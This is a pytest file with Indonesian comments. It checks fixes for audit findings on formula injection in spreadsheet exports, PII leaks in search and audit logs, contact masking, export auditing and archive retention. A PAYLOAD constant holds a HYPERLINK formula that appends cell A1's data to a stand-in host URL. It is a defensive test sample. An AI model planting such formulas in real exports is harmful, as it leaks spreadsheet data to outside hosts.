"""P1-11 PII & ekspor (audit data 2026-12-12): S-16 (R3-10), S-19 (R3-13), S-20 (R3-14, E-58, KP-05).

Tanpa jaringan (mongomock, aplikasi in-process). Tiap tes gagal di kode lama:
- teks berawalan `=` dari form publik menjadi formula aktif di ekspor XLSX (openpyxl) / CSV;
- pencarian global mengembalikan dokumen pengguna UTUH (termasuk `password_hash`) ke semua pengguna login;
- daftar audit log menampilkan before/after mentah ke semua pemegang `admin.audit_log.read`;
- daftar karyawan terbuka menampilkan telepon/email utuh; `mask_pii` AI mati bawaan;
- unduhan ekspor tidak tercatat di jejak audit;
- `<koleksi>_archive` tidak terdaftar & tanpa retensi.
"""
import io

import pytest

from tests.inprocess_api import client, fresh_db, make_user, run

PAYLOAD = '=HYPERLINK("https://contoh.invalid/x?d="&A1,"Klik")'


@pytest.fixture()
def db(monkeypatch):
    mdb = fresh_db(monkeypatch, "p1pii")
    import server  # noqa: F401
    return mdb


# ---------------------------------------------------------------- S-16 formula injection

def test_export_safe_cells():
    from core.export_safe import is_formula_like, safe_cell, safe_row
    assert safe_cell(PAYLOAD) == "'" + PAYLOAD
    for v in ("+62 812", "-cmd", "@SUM(A1)", "\t=1", "\r=1"):
        assert safe_cell(v).startswith("'")
    for v in ("-1500", "+12.5", "3,5", "biasa", 12, None, -3.2):      # angka & teks biasa tidak berubah
        assert safe_cell(v) == v and not is_formula_like(v)
    assert safe_row({"a": "=1+1", "b": 2}) == {"a": "'=1+1", "b": 2}


def test_openpyxl_reports_never_store_formulas():
    """Semua laporan openpyxl disimpan lewat `excel_export_service.workbook_to_bytes` (kode lama: formula tetap)."""
    import openpyxl
    from services.excel_export_service import workbook_to_bytes
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["Nama", "Catatan"])
    ws.append([PAYLOAD, "=1+1"])
    data = workbook_to_bytes(wb)
    ws2 = openpyxl.load_workbook(io.BytesIO(data)).active
    assert [c.data_type for c in ws2[2]] == ["s", "s"]
    assert ws2["A2"].value == PAYLOAD                                     # teks tetap terbaca utuh


def test_ai_report_xlsx_writes_text_not_formula():
    """Laporan Excel Asisten AI (xlsxwriter): sel teks dari data tidak menjadi formula (kode lama: formula aktif)."""
    import openpyxl
    from services.ai.agent import reports
    spec = {"title": "Uji", "subtitle": "", "format": "xlsx",
            "sections": [{"heading": "Tamu", "text": "", "table": {"columns": ["Nama"], "rows": [[PAYLOAD]],
                                                                   "number_format": "num"}}]}
    wb = openpyxl.load_workbook(io.BytesIO(reports.build_xlsx(spec)))
    assert not [c.coordinate for ws in wb.worksheets for row in ws.iter_rows() for c in row if c.data_type == "f"]
    assert wb["Tamu"]["A4"].value == PAYLOAD


# ---------------------------------------------------------------- S-20 / KP-05 PII

def test_global_search_returns_display_fields_only_and_masks_email(db):
    async def go():
        await db.users.insert_one({"id": "u-budi", "full_name": "Budi Santoso", "email": "budi@contoh.com",
                                   "status": "active", "password_hash": "$2b$12$abcdefghijklmnopqrstuv",
                                   "role_ids": [], "outlet_ids": ["*"], "deleted_at": None})
        await db.employees.insert_one({"id": "e1", "code": "E1", "full_name": "Budi Karyawan", "nik": "3171234567890001",
                                       "bank_account": "1234567890", "phone": "081234567890", "deleted_at": None})
        plain = await make_user(db, ["procurement.pr.read"])
        reader = await make_user(db, ["admin.user.read"])
        pii = await make_user(db, ["admin.user.read", "admin.pii.read"])
        async with client() as c:
            return [(await c.get("/api/search", headers=h, params={"q": "budi"})).json()["data"]
                    for h in (plain, reader, pii)]

    plain, reader, pii = run(go())
    blob = repr([plain, reader, pii])
    assert "password_hash" not in blob and "$2b$" not in blob                     # kode lama: dokumen utuh
    assert "3171234567890001" not in blob and "1234567890" not in blob
    assert plain["users"] == []
    assert reader["users"][0]["email"] != "budi@contoh.com" and reader["users"][0]["full_name"] == "Budi Santoso"
    assert pii["users"][0]["email"] == "budi@contoh.com"
    assert plain["employees"][0]["full_name"] == "Budi Karyawan"


def test_audit_log_raw_values_only_for_raw_reader(db):
    from core.audit import log as audit_log

    async def go():
        await audit_log(user_id="u-x", entity_type="employees", entity_id="e1", action="update",
                        before={"phone": "081200000001", "full_name": "A"}, after={"phone": "081299999999", "full_name": "A"})
        reader = await make_user(db, ["admin.audit_log.read"])
        raw = await make_user(db, ["admin.audit_log.read", "admin.audit_log.read_raw"])
        async with client() as c:
            a = (await c.get("/api/admin/audit-log", headers=reader)).json()
            b = (await c.get("/api/admin/audit-log", headers=raw)).json()
        return a, b

    a, b = run(go())
    row_a = next(r for r in a["data"] if r["entity_id"] == "e1")
    row_b = next(r for r in b["data"] if r["entity_id"] == "e1")
    assert "before" not in row_a and "081299999999" not in repr(row_a)          # kode lama: before/after mentah
    assert row_a["changed_fields"] == ["phone"] and row_a["redacted"] is True and a["meta"]["raw"] is False
    assert row_b["after"]["phone"] == "081299999999" and b["meta"]["raw"] is True


def test_raw_audit_and_pii_permissions_registered_and_granted():
    from core.perms_catalog import PERMISSIONS_CATALOG
    from services.rbac_sync import GRANTS
    codes = {p["code"] for p in PERMISSIONS_CATALOG}
    assert {"admin.audit_log.read_raw", "admin.pii.read"} <= codes
    owner = set(GRANTS.get("OWNER") or [])
    assert {"admin.audit_log.read_raw", "admin.pii.read"} <= owner


def test_employee_directory_masks_contact_for_general_roles(db):
    async def go():
        await db.outlets.insert_one({"id": "o1", "code": "O1", "name": "O1", "deleted_at": None})
        admin = await make_user(db, ["*"])
        general = await make_user(db, ["admin.master_data.read"])
        async with client() as c:
            r = await c.post("/api/master/employees", headers=admin, json={
                "code": "E1", "full_name": "Siti", "outlet_id": "o1", "phone": "081234567890",
                "email": "siti@contoh.com"})
            eid = r.json()["data"]["id"]
            g = (await c.get(f"/api/master/employees/{eid}", headers=general)).json()["data"]
            a = (await c.get(f"/api/master/employees/{eid}", headers=admin)).json()["data"]
        return g, a

    g, a = run(go())
    assert g["full_name"] == "Siti" and g["phone"] != "081234567890" and g["email"] != "siti@contoh.com"
    assert a["phone"] == "081234567890" and a["email"] == "siti@contoh.com"


def test_ai_mask_pii_on_by_default(db):
    from services.ai import client as ai_client

    async def go():
        return (await ai_client.get_policy())["mask_pii"]

    assert run(go()) is True                                                       # kode lama: False


# ---------------------------------------------------------------- S-19 akses massal

def test_export_download_is_audited(db):
    async def go():
        hdr = await make_user(db, ["procurement.pr.read"])
        async with client() as c:
            r = await c.get("/api/procurement/prs/export/xlsx", headers=hdr)
        rows = await db.audit_log.find({"action": "export_download"}, {"_id": 0}).to_list(10)
        return r.status_code, r.headers.get("content-disposition", ""), rows, hdr["X-Test-User"]

    code, cd, rows, uid = run(go())
    assert code == 200 and "attachment" in cd
    assert len(rows) == 1 and rows[0]["user_id"] == uid and rows[0]["entity_type"] == "data_access"
    assert rows[0]["after"]["path"] == "/api/procurement/prs/export/xlsx"


def test_automation_runs_are_audited(db):
    """Otomasi AI bertindak atas nama pemiliknya → tiap run tercatat di jejak audit (kode lama: hanya ai_automation_runs)."""
    from services.ai.automations import run_one

    async def go():
        await run_one({"id": "auto-1", "owner_id": "pemilik-hilang", "kind": "kondisi", "name": "Uji"}, manual=True)
        return await db.audit_log.find({"entity_type": "ai_automation"}, {"_id": 0}).to_list(5)

    rows = run(go())
    assert len(rows) == 1 and rows[0]["action"] == "run" and rows[0]["user_id"] == "pemilik-hilang"
    assert rows[0]["after"]["status"] == "error"


# ---------------------------------------------------------------- S-20 retensi arsip

def test_archives_registered_with_final_retention():
    """E-58: `<koleksi>_archive` dulu tak terdaftar (Data Management/backup buta) dan disimpan selamanya."""
    from core import collections as reg
    for src, pol in reg.RETENTION.items():
        if pol.action != "archive":
            continue
        arch = src + reg.ARCHIVE_SUFFIX
        assert reg.is_registered(arch) and reg.get(arch) is not None
        assert reg.RETENTION[arch].action == "delete" and reg.RETENTION[arch].days >= pol.days
    assert reg.RETENTION["audit_log_archive"].days >= 3650 and reg.legal_hold_reason("audit_log_archive")
    for coll in ("job_applications", "content_analytics_daily", "telegram_webhook_updates"):
        assert coll in reg.RETENTION
